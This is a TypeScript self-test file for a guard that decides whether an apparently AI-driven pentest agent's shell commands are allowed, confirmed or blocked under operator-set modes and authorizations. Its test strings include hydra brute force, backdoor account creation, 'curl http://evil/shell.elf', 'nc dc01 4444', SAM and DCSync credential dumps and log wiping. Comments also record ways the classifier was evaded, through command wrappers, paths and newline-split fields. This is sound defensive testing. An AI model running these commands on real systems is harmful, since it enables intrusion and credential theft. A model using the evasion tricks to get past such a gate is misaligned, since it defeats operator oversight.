/**
 * gekko-panel-selftest — deterministic cases for spec 001 (AC01–AC16, pure-logic side).
 *
 * Run by the EXISTING guard gate (gekko-guard.ts imports runPanelSelftest), so one command
 * covers everything (AC17):
 *   GEKKO_GUARD_SELFTEST=1 node --experimental-strip-types toolbox/gekko-guard.ts
 * Standalone:
 *   GEKKO_PANEL_SELFTEST=1 node --experimental-strip-types toolbox/gekko-panel-selftest.ts
 *
 * No network, model, target or real tmux: Pi/tmux are injected doubles and the clock is
 * synthetic. The real-TUI and real-tmux smokes (plan §6) COMPLEMENT this gate, not replace it.
 * Case names match the spec's "Test obligatorio" column.
 */
import { language, loadLanguage, setLanguage, t } from "./panel/i18n.ts";
import { existsSync, readFileSync, mkdtempSync, writeFileSync, chmodSync, symlinkSync, rmSync, mkdirSync, copyFileSync, cpSync, lstatSync, readlinkSync, readdirSync, unlinkSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import {
  newMode, resetMode, requestMode, takeModeNotice, modeNotice,
  classifyChange, scriptRefs, isAttributable, authorizedFor, admitChange, policyRows, policyChecked, toggleTechnique, ALWAYS_CONFIRM, POLICY_TECHNIQUES, type Authorization,
  newActivity, onToolStart, onToolWaiting, onToolEnd, projectActivity,
  newKbLog, recordKb, recordKbFromCommand, kbSummary, kbAttribute, KB_COVERAGE, kbFiles, kbViewLines,
  redactCommand, auditLine,
  newRegistry, registerShell, isOwn, refreshShells, pruneClosedShells, captureOwn, validSocketLabel, socketsToProbe, liveShellAlive, type TmuxDriver, type AliveResult, type Shell,
  creationResult, createdResult, killResult, sendKeysText,
  mirrorDecision, mirrorWindowArgs, mirrorDetachArgs, mirrorWindowName, staleMirrors, sendArgs, switchVerdict, viewRows, policyOverlayBody, navBindings, NAV_KEYS, type MirrorInput,
  stripControl, redactSummary, compactView, canOfferAggressive, guardStatusLine, type GuardHealth,
  nextShellState, parseModeCommand, panelDetailLines, type PanelDetail,
  newRuntime, runtime, buildPanelState, validReportUrl, parsePanelState, countFindings, CARD_IDS, type PanelState,
  policyMinsFromEnv, durationOptions, nextDuration, durationLabel, untilFor, remainingLabel, currentDuration, resetPolicyDuration, SESSION_UNTIL, BRUTEFORCE_MAX_MINS, techniqueBoard, ROW_CAP,
  MIRROR_LIST_FORMAT, mirrorSidMark, parseMirrorWindows, mirrorsToReopen,
  execSessionDecision, execStateAtLoad, containerIdentityVerdict, samePlace, placesToProbe, otherPlaceShells, execRow, execConfirmLines, execStepKey, validPlace, type ExecConfirmInput, type ExecInput,
  panelTick, readCompactionEnabled, parseShortstat, type PanelIo,
  renderRail, renderBar, sidebarBindings, vlen, parseMouse, toggleAt, handleKey, parseUi, serializeUi, ROLE_RE, resolveTheme, FALLBACK_HEX, type PanelUi, type RailTheme,
  DEFAULT_APPEARANCE, APPEARANCE_CHOICES, validateAppearancePrefs, parseAppearancePrefs, mergeAppearancePrefs, dockWidthForPreset, separatorGlyph,
  extractContainerNetIps, renderShortcutsBar, renderSummaryOverlay, renderPreferencesOverlay, filterAppearanceFields, styleOverlayBox,
  OPERATOR_OVERLAY_WIDTH, renderPolicyOverlay,
  renderPanelFocusBar, tmuxConsoleStyle, type AppearanceTheme,
} from "./gekko-panel.ts";

// AC17: ACs of spec 008 whose cases MUST run. Later tasks append their ACs here (T2: 2,3,4,11,12;
// T3: 8,9 (done); T4: 5,7,14,19 (done); T5: 10,13,6 (done); T6: 16; T9: 21 (done)).
export const EXPECTED_008_ACS = [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 16, 17, 18, 19, 20, 21];
export function missingAcs(counts: Map<number, number>, expected: number[]): number[] { return expected.filter((n) => !counts.get(n)); }

// `counts` (id → casos ejecutados) lo comparte el guard para la trazabilidad REQ ↔ selftest. Un caso
// `008-ACn:` se atribuye a REQ-TUI-0nn (el AC n de la spec 008, reconciliado en la spec viva); el
// resto, al req("…") vigente.
// Contrato por texto del proceso del rail (AC2, spec 014): sólo lee, dibuja y guarda su plegado. Devuelve las violaciones.
// shortcut: regex sobre el texto sin comentarios; un camino armado dinámicamente (eval, cadenas pegadas) no lo ve — la frontera
// real es que el rail no tiene ningún módulo con que hacerlo; mejorar si el rail gana dependencias.
export function railViolations(text: string): string[] {
  const code = text.replace(/^\s*\/\/.*$/gm, "").replace(/\s\/\/ .*$/gm, ""), v: string[] = [];
  const allowedMods = ["node:fs", "node:path", "./gekko-panel.ts"];
  for (const m of code.matchAll(/\bimport\s*(?:[\w*{}\s,]+?\s*from\s*)?["']([^"']+)["']/g)) if (!allowedMods.includes(m[1])) v.push(`importa ${m[1]}`);
  if (/\brequire\s*\(|\bimport\s*\(|process\.binding|\beval\s*\(|new Function/.test(code)) v.push("carga código dinámicamente");
  const fsNames = /import\s*\{([^}]*)\}\s*from\s*["']node:fs["']/.exec(code)?.[1].split(",").map((x) => x.trim()).filter(Boolean) ?? [];
  for (const n of fsNames) if (!["readFileSync", "writeFileSync", "renameSync", "unlinkSync"].includes(n)) v.push(`importa fs.${n}`);
  if (/\b(child_process|spawn\w*|exec\w*|fork|docker|fetch)\b|GEKKO_EXEC|GEKKO_TOOLBOX|\bexec["'`\/]/i.test(code)) v.push("nombra un proceso, docker o el archivo/variable de modo");
  for (const m of code.matchAll(/\bwriteFileSync\(\s*([^,)]+?)\s*,/g)) if (!["ALIVE", 'UI_PATH + ".tmp"'].includes(m[1])) v.push(`escribe ${m[1]}`);
  for (const m of code.matchAll(/\brenameSync\(\s*([^)]*)\)/g)) if (m[1].replace(/\s+/g, " ") !== 'UI_PATH + ".tmp", UI_PATH') v.push(`renombra ${m[1]}`);
  for (const m of code.matchAll(/\bunlinkSync\(\s*([^)]*)\)/g)) if (m[1] !== "ALIVE") v.push(`borra ${m[1]}`);
  for (const [k, re] of [["ALIVE", /const ALIVE = PATH \+ "\.alive";/], ["UI_PATH", /const UI_PATH = join\(dirname\(PATH\), "panel\.ui\.json"\);/]] as const) if (!re.test(code)) v.push(`${k} no es la ruta esperada`);
  return v;
}
const J0 = JSON.stringify;

export function runPanelSelftest(counts: Map<string, number> = new Map()): number {
  let bad = 0;
  let cur = "";
  const req = (id: string) => { cur = id; counts.set(id, counts.get(id) ?? 0); };
  const acCounts = new Map<number, number>();
  const runtimeAtStart = JSON.stringify(runtime); // shared singleton: no 008 reducer may touch it (AC14), so snapshot before ANY case
  const ok = (c: boolean, m: string) => {
    const ac = /^008-AC(\d+):/.exec(m);
    if (ac) acCounts.set(+ac[1], (acCounts.get(+ac[1]) ?? 0) + 1);
    const id = ac ? `REQ-TUI-${ac[1].padStart(3, "0")}` : cur;
    counts.set(id, (counts.get(id) ?? 0) + 1);
    if (!c) { console.error("FAIL [panel]:", m); bad++; }
  };

  req("REQ-MODE-001");
  // ── AC01 mode-default-and-origin ──
  const m = newMode();
  ok(m.effective === "default", "AC01: nueva sesión inicia DEFAULT");
  // tool output / file content cannot change the mode — there is simply no function that
  // takes model/target data and flips it; only requestMode (operator callback) does.
  const beforeRev = m.revision;
  requestMode(m, "aggressive", () => true);
  ok(m.effective === "aggressive" && m.revision > beforeRev, "AC01: acción del operador activa AGRESIVO");
  resetMode(m);
  ok(m.effective === "default" && m.requested === "default", "AC01: reload/reanudación resetea a DEFAULT (no hereda AGRESIVO)");

  req("REQ-MODE-002");
  // ── AC02 mode-live-boundary ──
  const m2 = newMode();
  requestMode(m2, "aggressive", () => true);
  ok(m2.effective === "aggressive", "AC02: alternar cambia la próxima admisión");
  const n1 = takeModeNotice(m2);
  ok(n1 !== null && n1.includes("AGGRESSIVE"), "AC02: el modo vigente llega al siguiente request del modelo");
  ok(takeModeNotice(m2) === null, "AC02: un aviso ya entregado no se repite");
  // rapid changes end in the last selected mode; an obsolete notice (the un-taken intermediate)
  // is DROPPED, not queued. Sequence ends AGGRESSIVE while an intermediate was DEFAULT, so a
  // buggy FIFO impl that returned the oldest un-taken notice would say DEFAULT and fail here.
  requestMode(m2, "default", () => true);      // intermediate (un-taken)
  requestMode(m2, "aggressive", () => true);   // final
  const nLast = takeModeNotice(m2);
  ok(m2.effective === "aggressive" && nLast !== null && nLast.includes("AGGRESSIVE") && !nLast.includes("DEFAULT"),
    "AC02: cambios rápidos terminan en el último modo y el aviso obsoleto se descarta");

  req("REQ-MODE-003");
  // ── AC03 mode-apply-failure-and-running-tools ──
  const m3 = newMode();
  requestMode(m3, "aggressive", () => true);
  requestMode(m3, "default", () => false); // apply fails
  ok(m3.effective === "aggressive" && m3.error !== null && !m3.pending, "AC03: aplicación fallida no muestra éxito (efectivo intacto, error visible)");

  req("REQ-ADM-001");
  // ── AC04 mode-policy-matrix ──
  const now = 1_000_000;
  const auth: Authorization[] = [
    { target: "192.0.2.10", action: "account", until: now + 3600_000 },
    { target: "192.0.2.10", action: "binary-upload", until: now - 1 }, // expired
    { target: "*", action: "bruteforce", until: now + 3600_000 },
  ];
  // classification is explicit; unknown stays "other" (uncertainty visible)
  ok(classifyChange("net user hacker Passw0rd /add 192.0.2.10") === "account", "AC04: clasifica alta de cuenta");
  ok(classifyChange("passwd root") === "password", "AC04: clasifica cambio de contraseña");
  ok(classifyChange("hydra -l root -P rock.txt 192.0.2.10 ssh") === "bruteforce", "AC04: clasifica brute-force");
  ok(classifyChange("certutil -urlcache -f http://192.0.2.10/x.exe x.exe") === "binary-upload", "AC04: clasifica carga de binario");
  ok(classifyChange("nmap -sV 192.0.2.10") === "other", "AC04: acción no sensible = other");
  req("REQ-ADM-002");
  // movimiento lateral = CONFIRM gate (permitido pero se pregunta); el scope lo acota antes
  for (const lm of ["psexec.py corp/u@192.0.2.10", "python3 wmiexec.py h@192.0.2.10", "evil-winrm -i 192.0.2.10 -u u -p p", "Enter-PSSession -ComputerName 192.0.2.10", "wmic /node:192.0.2.10 process call create calc"])
    ok(classifyChange(lm) === "lateral", `AC04: clasifica movimiento lateral (${lm.split(" ")[0]})`);
  ok(classifyChange("grep psexec /work/notes.md") === "other", "AC04: 'psexec' como argumento de lectura NO es lateral");
  ok(admitChange("default", "psexec.py corp/u@192.0.2.10", [], now, true).action === "confirm", "AC04: DEFAULT pregunta antes de moverse lateral");
  ok(admitChange("aggressive", "psexec.py corp/u@192.0.2.10", toggleTechnique([], "lateral", now, 60), now, true).action === "allow", "AC04: lateral tildado ⇒ AGRESIVO auto-aprueba");
  ok(admitChange("aggressive", "psexec.py corp/u@192.0.2.10", [], now, true).action === "confirm", "AC04: lateral sin tildar ⇒ AGRESIVO igual pregunta");
  req("REQ-ADM-003");
  // read-FP negatives (regression guard for the command-position anchor fix): reads/enum/args
  // that merely CONTAIN a sensitive word must classify as "other" and NOT block.
  for (const safe of ["cat /etc/passwd", "grep -ri useradd kb/", "less /var/log/useradd.log", "net user administrator /domain", "curl http://site/upload.php"]) {
    ok(classifyChange(safe) === "other", `AC04: lectura/enum ${JSON.stringify(safe)} NO es un cambio (fix FP)`);
    ok(admitChange("default", safe, [], now, false).action === "allow", `AC04: ${JSON.stringify(safe)} no se bloquea sin TUI (fix FP)`);
  }
  ok(classifyChange("useradd bob") === "account" && classifyChange("sudo useradd bob") === "account" && classifyChange("/usr/sbin/useradd bob") === "account", "AC04: verbo en posición de comando (inicio/sudo/bin-path) sí clasifica");
  // Anclaje por campo: el guard construye `hay` uniendo los campos con "\n" (no espacio) para que un
  // verbo en un campo NO-primero (p. ej. session_send {input:"useradd …"}) siga anclado. Regresión
  // del falso-negativo del clasificador que permitía evadir la confirmación vía shell persistente.
  ok(classifyChange("s\nuseradd evil") === "account", "AC04: verbo tras salto de línea (campo no-primero) SÍ clasifica");
  ok(classifyChange("s useradd evil") === "other", "AC04: verbo tras espacio simple NO ancla (por eso el guard une con \\n)");
  ok(classifyChange("probe\nhydra -l root -P rock.txt 10.0.0.9 ssh") === "bruteforce", "AC04: brute-force en campo no-primero se detecta con anclaje por \\n");
  req("REQ-ADM-004");
  // DEFAULT confirms a password change
  ok(admitChange("default", "passwd root", auth, now, true).action === "confirm", "AC04: DEFAULT confirma cambio de contraseña");
  req("REQ-ADM-005");
  // broadened vectors that must NOT slip to "other → allow"
  ok(admitChange("default", "nxc smb 192.0.2.10 -u users.txt -p pass.txt", [], now, true).action === "block", "AC04: nxc con wordlist = brute-force (bloqueado sin autorización)");
  ok(admitChange("default", "crackmapexec smb 192.0.2.10 -u admin -p passwords.txt", [], now, true).action === "block", "AC04: crackmapexec con archivo de claves bloqueado");
  ok(classifyChange("kerbrute userenum -d corp.local users.txt") === "bruteforce", "AC04: kerbrute = brute-force");
  // FIX-A (audit fail-open): brute-force is DENY-WINS and must survive command WRAPPERS. The old
  // CMD-position anchor let every wrapper SLIP (verified: proxychains/timeout/sudo -u/bash -c/nice).
  for (const w of [
    "proxychains hydra -l root -P rock.txt 10.0.0.9 ssh",
    "timeout 300 hydra -l root -P rock.txt 10.0.0.9 ssh",
    "sudo -u svc hydra -l root -P rock.txt 10.0.0.9 ssh",
    "bash -c 'hydra -l root -P rock.txt 10.0.0.9 ssh'",
    "nice -n 10 medusa -h 10.0.0.9 -u root -P rock.txt -M ssh",
    "proxychains4 ncrack -p 22 10.0.0.9",
  ]) ok(classifyChange(w) === "bruteforce", `AC04/FIX-A: brute-force tras wrapper NO evade (${w.split(" ")[0]})`);
  // ...and the shell-word edge must NOT false-positive on the tool name inside a URL / path / filename,
  // nor on password-list-less enumeration (cme/nxc without -P):
  for (const n of [
    "curl -sS http://10.0.0.9/hydra-status",
    "cat /opt/hydra/wordlist.txt",
    "echo results-hydra.log",
    "nxc smb 10.0.0.9 -u guest --shares",
    "crackmapexec smb 10.0.0.9 --users",
  ]) ok(classifyChange(n) === "other", `AC04/FIX-A: no FP de brute-force (${JSON.stringify(n).slice(0, 28)})`);
  // FIX-A2 (2º audit): deny-wins debe atrapar TAMBIÉN la invocación por PATH — el borde shell-word solo
  // perdía /usr/bin/hydra, ./hydra, /opt/hydra/hydra (slip verificado). El prefijo de path lo cierra
  // SIN reintroducir el FP de URL que un '/' pelado en el borde izquierdo causaría:
  for (const p of [
    "/usr/bin/hydra -l r -P p 10.0.0.9 ssh",
    "./hydra -l r -P p 10.0.0.9 ssh",
    "/opt/hydra/hydra -l r -P p 10.0.0.9 ssh",
    "proxychains /usr/bin/hydra -l r -P p 10.0.0.9 ssh",
  ]) ok(classifyChange(p) === "bruteforce", `AC04/FIX-A2: brute-force por path NO evade (${p.split(" ")[0]})`);
  ok(classifyChange("curl -sS http://10.0.0.9/hydra") === "other", "AC04/FIX-A2: URL que TERMINA en /hydra NO es brute-force");
  ok(classifyChange("cat /opt/hydra/wordlist.txt") === "other", "AC04/FIX-A2: path que CONTIENE hydra/ (no invocación) NO es brute-force");
  // GAP-59: deny-wins también por ruta relativa, `~` o variable y por nombre variante (`.exe`, `thc-`),
  // en posición de comando: sin autorización nombrada ⇒ block aun en AGRESIVO.
  const bf59: Authorization[] = [{ target: "10.0.0.9", action: "bruteforce", until: now + 1e6 }];
  for (const c of [
    "tools/hydra -l a -P p.txt ssh://10.0.0.9",
    "~/hydra -l a -P p.txt ssh://10.0.0.9",
    "$HOME/bin/hydra -l a -P p.txt ssh://10.0.0.9",
    "${HOME}/bin/hydra -l a -P p.txt ssh://10.0.0.9",
    "hydra.exe -l a -P p.txt ssh://10.0.0.9",
    "thc-hydra -l a -P p.txt ssh://10.0.0.9",
    "tools/medusa.exe -h 10.0.0.9 -u root -P p.txt -M ssh",
    "  sudo ~/bin/ncrack -p 22 10.0.0.9",
  ]) {
    const tag = c.trim().split(" -")[0];
    ok(classifyChange(c) === "bruteforce", `GAP-59: brute-force por ruta relativa/~/variable o nombre variante clasifica (${tag})`);
    ok(admitChange("aggressive", c, [], now, true).action === "block", `GAP-59: sin autorización → block en AGRESIVO (${tag})`);
    ok(admitChange("default", c, bf59, now, true).action === "allow", `GAP-59 control: la autorización nombrada para la IP lo sigue cubriendo (${tag})`);
  }
  ok(classifyChange("cd /opt/thc\ntools/hydra -l a -P p.txt ssh://10.0.0.9") === "bruteforce" && classifyChange("cd /opt/thc; thc-hydra -l a -P p.txt ssh://10.0.0.9") === "bruteforce",
    "GAP-59: tras salto de línea o ';' también es posición de comando");
  // revisión de GAP-59: una redirección pegada al nombre (`hydra>out`, `ncrack<x`) no lo saca del clasificador (bash lo ejecuta igual)
  for (const c of ["hydra>out1.txt -l admin -P pass.txt ssh://10.0.0.9", "tools/hydra>out1.txt -l admin -P pass.txt ssh://10.0.0.9", "/usr/bin/hydra>out1.txt -l a -P p.txt ssh://10.0.0.9",
    "medusa>o -h 10.0.0.9 -u a -P p.txt", "ncrack<x -p 22 10.0.0.9", "tools/hydra</dev/null -l a -P p.txt ssh://10.0.0.9", "proxychains hydra>o -l a -P p.txt ssh://10.0.0.9"]) {
    ok(classifyChange(c) === "bruteforce", `GAP-59: redirección pegada al nombre clasifica (${c.split(" -")[0]})`);
    ok(admitChange("aggressive", c, [], now, true).action === "block" && admitChange("default", c, [], now, false).action === "block", `GAP-59: redirección pegada, sin autorización → block en ambos modos (${c.split(" -")[0]})`);
  }
  for (const n of ["grep -c '<hydra>' report.xml", "echo 'ver <medusa> en la doc'", "curl -sS http://10.0.0.9/hydra>page.html", "nmap -sV 10.0.0.9 2>hydra.log", "sort <hydra.txt >out.txt"])
    ok(classifyChange(n) === "other" && admitChange("default", n, [], now, true).action === "allow", `GAP-59 control: '<' o '>' junto al nombre sin ser el comando no es brute-force (${n.slice(0, 30)})`);
  // control: sólo en posición de comando — leer, listar, descargar o entrar a esas rutas/nombres NO es un FP nuevo
  for (const n of [
    "cat tools/hydra",
    "ls -la ~/hydra",
    "file $HOME/bin/hydra",
    "sha256sum hydra.exe",
    "cd thc-hydra && ./configure && make",
    "git clone https://github.com/vanhauser-thc/thc-hydra",
    "curl -sS http://10.0.0.9/bin/hydra",
    "curl -sS http://10.0.0.9/tools/thc-hydra",
    "~/.local/bin/nxc smb 10.0.0.9 -u admin -p Password1 --shares", // la familia nxc no se amplía: no extiende el FP de GAP-47
    "~/go/bin/httpx -u http://10.0.0.9 -title",
    "tools/gobuster dir -u http://10.0.0.9 -w hydra.txt",
    "nmap -sV -p 22,80 10.0.0.9 -oN scans/hydra.exe.nmap",
  ]) {
    ok(classifyChange(n) === "other", `GAP-59 control: no es brute-force (${JSON.stringify(n).slice(0, 34)})`);
    ok(admitChange("default", n, [], now, true).action === "allow", `GAP-59 control: sigue pasando en DEFAULT (${JSON.stringify(n).slice(0, 34)})`);
  }
  req("REQ-ADM-001");
  ok(classifyChange("curl http://evil/shell.elf -o /tmp/s") === "binary-upload", "AC04: curl de un ejecutable = carga de binario");
  ok(classifyChange("scp implant.sh root@192.0.2.10:/tmp/") === "binary-upload", "AC04: scp de .sh = carga de binario");
  ok(classifyChange("usermod -aG sudo evil") === "account", "AC04: usermod -aG (privilegio) = cambio de cuenta");
  req("REQ-ADM-004");
  // DEFAULT confirms the three change-types (with TUI)
  ok(admitChange("default", "useradd bob 192.0.2.10", auth, now, true).action === "confirm", "AC04: DEFAULT confirma alta de cuenta");
  // AGGRESSIVE skips confirm only with current authorization for (target, action)
  ok(admitChange("aggressive", "useradd bob 192.0.2.10", auth, now, true).action === "allow", "AC04: AGRESIVO permite cuenta autorizada sin confirmar");
  ok(admitChange("aggressive", "certutil -urlcache -f http://192.0.2.10/x.exe x.exe", auth, now, true).action === "confirm", "AC04: AGRESIVO con autorización EXPIRADA no auto-aprueba (cae a confirmar)");
  ok(admitChange("aggressive", "useradd bob 203.0.113.9", auth, now, true).action === "confirm", "AC04: AGRESIVO sin autorización para ese objetivo no auto-aprueba");
  req("REQ-ADM-006");
  // ── Pre-autorización (estado de la checklist interactiva) — una VISTA sobre modo + auth ──
  const prows = policyRows("default", [], now);
  ok(prows[0].key === "aggressive" && prows[0].checked === false, "AC04/policy: fila 0 = modo AGRESIVO, destildado en DEFAULT");
  ok(prows.length === 9, "AC04/policy: 1 modo + 8 técnicas gated (5 base + persistence/cred-dump/service-control)");
  ok(prows.slice(1).every((r) => r.key !== "other"), "AC04/policy: ninguna técnica es 'other'");
  ok(!prows.some((r) => (r.key as string) === "dos"), "AC04/policy: DoS NUNCA es una casilla");
  ok(policyRows("aggressive", [], now)[0].checked === true, "AC04/policy: la fila de modo refleja AGRESIVO");
  // tildar brute-force crea una autorización que el guard admite; destildar vuelve a bloquear deny-wins
  const pon = toggleTechnique([], "bruteforce", now, 60);
  ok(policyChecked(pon, "bruteforce", now) === true, "AC04/policy: tildar brute-force crea autorización vigente (target *)");
  ok(admitChange("aggressive", "hydra -l a -P b 10.0.0.9 ssh", pon, now, true).action === "allow", "AC04/policy: tildado ⇒ el guard lo admite");
  const poff = toggleTechnique(pon, "bruteforce", now, 60);
  ok(policyChecked(poff, "bruteforce", now) === false, "AC04/policy: destildar quita la autorización");
  ok(admitChange("aggressive", "hydra -l a -P b 10.0.0.9 ssh", poff, now, true).action === "block", "AC04/policy: destildado ⇒ el guard vuelve a bloquear deny-wins");

  req("REQ-ADM-007");
  // ── Gates extra: persistence / cred-dump / service-control / log-cleanup ──
  ok(classifyChange("crontab -e") === "persistence" && classifyChange("schtasks /create /tn x /tr y.exe") === "persistence", "gate: cron/schtasks = persistencia");
  ok(classifyChange("crontab -l") === "other", "gate: crontab -l (listar) NO es persistencia (sin FP de lectura)");
  // GAP-59: `-u <usuario>` delante no esconde el alta (editar o instalar un archivo); listar/borrar siguen fuera
  for (const c of ["crontab -u root -e", "crontab -uroot -e", "sudo crontab -u www-data /tmp/cron.txt"])
    ok(classifyChange(c) === "persistence", `GAP-59: crontab con -u = persistencia (${c})`);
  for (const c of ["crontab -u root -l", "crontab -l -u root", "crontab -u root -r"])
    ok(classifyChange(c) === "other", `GAP-59 control: crontab -u de lectura/borrado NO es persistencia (${c})`);
  ok(classifyChange("secretsdump.py corp/u@192.0.2.10") === "cred-dump" && classifyChange("impacket-secretsdump -just-dc corp/u@dc") === "cred-dump", "gate: secretsdump/DCSync = cred-dump");
  ok(classifyChange("reg save hklm\\sam c:\\sam.hv") === "cred-dump", "gate: reg save SAM = cred-dump");
  ok(classifyChange("systemctl stop nginx") === "service-control" && classifyChange("iisreset /stop") === "service-control", "gate: stop/iisreset = service-control");
  ok(classifyChange("systemctl status nginx") === "other", "gate: systemctl status (lectura) NO es service-control");
  ok(classifyChange("wevtutil cl Security") === "log-cleanup" && classifyChange("rm /var/log/auth.log") === "log-cleanup" && classifyChange("echo '' > /var/log/syslog") === "log-cleanup", "gate: wevtutil cl / rm-log / truncar = log-cleanup");
  ok(classifyChange("cat /var/log/auth.log") === "other" && classifyChange("tail -f /var/log/syslog") === "other", "gate: LEER un log NO es log-cleanup (sin FP)");
  ok(admitChange("default", "systemctl stop nginx", [], now, true).action === "confirm", "gate: DEFAULT pregunta por service-control");
  ok(admitChange("aggressive", "systemctl stop nginx", toggleTechnique([], "service-control", now, 60), now, true).action === "allow", "gate: AGRESIVO + auth auto-aprueba service-control");
  req("REQ-ADM-008");
  ok(ALWAYS_CONFIRM.includes("log-cleanup") && admitChange("aggressive", "wevtutil cl Security", toggleTechnique([], "log-cleanup", now, 60), now, true).action === "confirm", "gate: log-cleanup NUNCA auto, ni en AGRESIVO con auth");
  ok(admitChange("default", "wevtutil cl Security", [], now, false).action === "block", "gate: log-cleanup sin TUI = bloqueo explicativo");
  req("REQ-ADM-009");
  // FIX: una técnica TILDADA (autorización general *) auto-aprueba aunque el comando sea compuesto —
  // si no, la casilla no servía para nada: todo comando real lleva &&/heredoc/pipes.
  const heredoc = "cd /work && cat > gk.ps1 <<'EOF'\nWrite-Output x\nEOF\nsmbclient //192.0.2.10/W -c 'cd web; put gk.ps1' | tail -1";
  ok(isAttributable(heredoc) === false, "AC04/policy: el comando real (heredoc+&&+pipe) NO es atribuible");
  ok(admitChange("aggressive", heredoc, toggleTechnique([], "binary-upload", now, 60), now, true).action === "allow",
    "AC04/policy: binary-upload TILDADO auto-aprueba un comando compuesto (fin de la confirmación infinita)");
  ok(admitChange("aggressive", heredoc, [], now, true).action === "confirm",
    "AC04/policy: sin tildar, el mismo comando sigue pidiendo confirmación");
  ok(admitChange("aggressive", heredoc, [{ target: "192.0.2.10", action: "binary-upload", until: now + 1e6 }], now, true).action === "confirm",
    "AC04/policy: una autorización por IP (no general) sigue exigiendo atribución");
  req("REQ-ADM-010");
  // compound/opaque command is never auto-approved even with a matching authorization
  ok(isAttributable("useradd bob 192.0.2.10") === true, "AC04: comando simple es atribuible");
  ok(isAttributable("useradd bob 192.0.2.10 && curl x | sh") === false, "AC04: comando compuesto no es atribuible");
  ok(admitChange("aggressive", "useradd bob 192.0.2.10 && curl x|sh", auth, now, true).action === "confirm", "AC04: AGRESIVO no auto-aprueba comando compuesto");
  // a newline bundles separate commands → non-attributable → never auto-approved (classifier evasion)
  ok(isAttributable("net user svc P /add\nscp p.exe root@192.0.2.10:/tmp/") === false, "AC04: multi-línea no es atribuible");
  ok(admitChange("aggressive", "net user svc P /add\nscp p.exe root@192.0.2.10:/tmp/", [{ target: "*", action: "account", until: now + 1e6 }], now, true).action === "confirm",
    "AC04: una autorización de cuenta NO cubre un binario empacado en la misma cadena");
  // each matched class is gated independently: account+password both present, only account authorized
  ok(admitChange("aggressive", "net user evil Pass1 /add", [{ target: "*", action: "account", until: now + 1e6 }], now, true).action === "confirm",
    "AC04: clase password sin autorizar impide la auto-aprobación aunque account sí lo esté");
  // target attribution comes from the COMMAND only — a stray authorized IP in another field doesn't count
  ok(admitChange("aggressive", "net user evil Pass1 /add /work/eng-10.0.0.5/notes", [{ target: "10.0.0.5", action: "account", until: now + 1e6 }], now, true, "net user evil Pass1 /add").action === "confirm",
    "AC04: IP autorizada en un campo ajeno no satisface la atribución");
  // GAP-60: la atribución falla cerrada también en brute-force (deny-wins ⇒ block, no confirm): una
  // autorización por IP no cubre un comando compuesto que además ataca otro host.
  const bfIp: Authorization[] = [{ target: "10.0.0.9", action: "bruteforce", until: now + 1e6 }];
  for (const c of [
    "hydra -l a -P p.txt ssh://10.0.0.9; hydra -l a -P p.txt ssh://dc01.corp.local",
    "hydra ssh://10.0.0.9\nmedusa -h fileserver -U u.txt -P p.txt",
    "hydra -l a -P p.txt ssh://10.0.0.9 >(medusa -h fileserver -U u.txt -P p.txt)",
    "hydra -l a -P p.txt ssh://10.0.0.9 && hydra -l a -P p.txt ssh://dc01.corp.local | tee o.txt",
  ]) {
    const tag = JSON.stringify(c.slice(26, 40));
    ok(authorizedFor(bfIp, c, "bruteforce", now) === false, `GAP-60: authorizedFor no casa una auth por IP con un compuesto (${tag})`);
    for (const md of ["default", "aggressive"] as const)
      ok(admitChange(md, c, bfIp, now, true).action === "block", `GAP-60: brute-force compuesto con auth por IP → block en ${md} (${tag})`);
    ok(admitChange("default", c, auth, now, true).action === "allow", `GAP-60 control: la autorización general (*) sigue cubriendo el compuesto (${tag})`);
  }
  ok(authorizedFor(bfIp, "hydra -l a -P p.txt ssh://10.0.0.9", "bruteforce", now) === true
    && admitChange("default", "hydra -l a -P p.txt ssh://10.0.0.9", bfIp, now, true).action === "allow", "GAP-60 control: brute-force simple contra la IP autorizada sigue permitido");
  // revisión de GAP-60: `&`, `;` y `|` cuentan también DENTRO de comillas (forma web de hydra); el motivo lo tiene que decir
  for (const c of ['hydra -l admin -P pass.txt 10.0.0.9 http-post-form "/login.php:user=^USER^&pass=^PASS^:F=incorrect"', "hydra -l a -p 'P&ss;1' 10.0.0.9 ssh", "hydra -l a -P p.txt -o 'res|ults.txt' 10.0.0.9 ssh", "hydra -l a -P p.txt ssh://10.0.0.9 | tee o.txt"]) {
    const adm = admitChange("default", c, bfIp, now, true);
    ok(adm.action === "block" && /compuesto/.test(adm.reason) && adm.reason.includes("`*`"), `GAP-60: con auth por IP, separador (también entre comillas) → block y el motivo nombra el compuesto y la autorización * (${c.slice(0, 34)})`);
    ok(admitChange("default", c, auth, now, true).action === "allow", `GAP-60 control: la autorización * lo cubre (${c.slice(0, 34)})`);
  }
  // GAP-60: la sustitución de proceso >(…) / <(…) lanza otro comando ⇒ compuesto, no atribuible (`;` = control)
  const acIp: Authorization[] = [{ target: "10.0.0.9", action: "account", until: now + 1e6 }];
  for (const c of ["useradd evil -c 10.0.0.9 >(nc dc01 4444)", "useradd evil -c 10.0.0.9 <(curl http://dc01/x)", "useradd evil -c 10.0.0.9 ; nc dc01 4444"]) {
    ok(isAttributable(c) === false, `GAP-60: sustitución de proceso / ';' no es atribuible (${c.slice(25, 27)})`);
    ok(admitChange("aggressive", c, acIp, now, true).action === "confirm", `GAP-60: AGRESIVO no auto-aprueba con auth por IP una sustitución de proceso / ';' (${c.slice(25, 27)})`);
  }
  for (const c of ["useradd evil -c 10.0.0.9", "useradd evil -c 10.0.0.9 > out.txt", "useradd evil -c 10.0.0.9 < in.txt"])
    ok(isAttributable(c) === true && admitChange("aggressive", c, acIp, now, true).action === "allow", `GAP-60 control: simple o con redirección a archivo sigue auto-aprobado (${c.slice(25) || "simple"})`);
  // control: recon benigno (clase other) con pipe o sustitución de proceso no pasa por la atribución
  for (const c of ["nmap -sV -p 22,80 10.0.0.9 | tee nmap.txt", "curl -s http://10.0.0.9/ > index.html", "diff <(curl -s http://10.0.0.9/a) <(curl -s http://10.0.0.9/b)"])
    for (const md of ["default", "aggressive"] as const)
      ok(admitChange(md, c, [], now, true).action === "allow", `GAP-60 control: comando benigno sigue pasando en ${md} (${c.split(" ")[0]})`);
  req("REQ-ADM-005");
  // brute-force: blocked unless named authorization; never enabled by mode alone
  ok(admitChange("default", "hydra -l root -P p.txt 10.0.0.9 ssh", auth, now, true).action === "allow", "AC04: brute-force con autorización * vigente permitido");
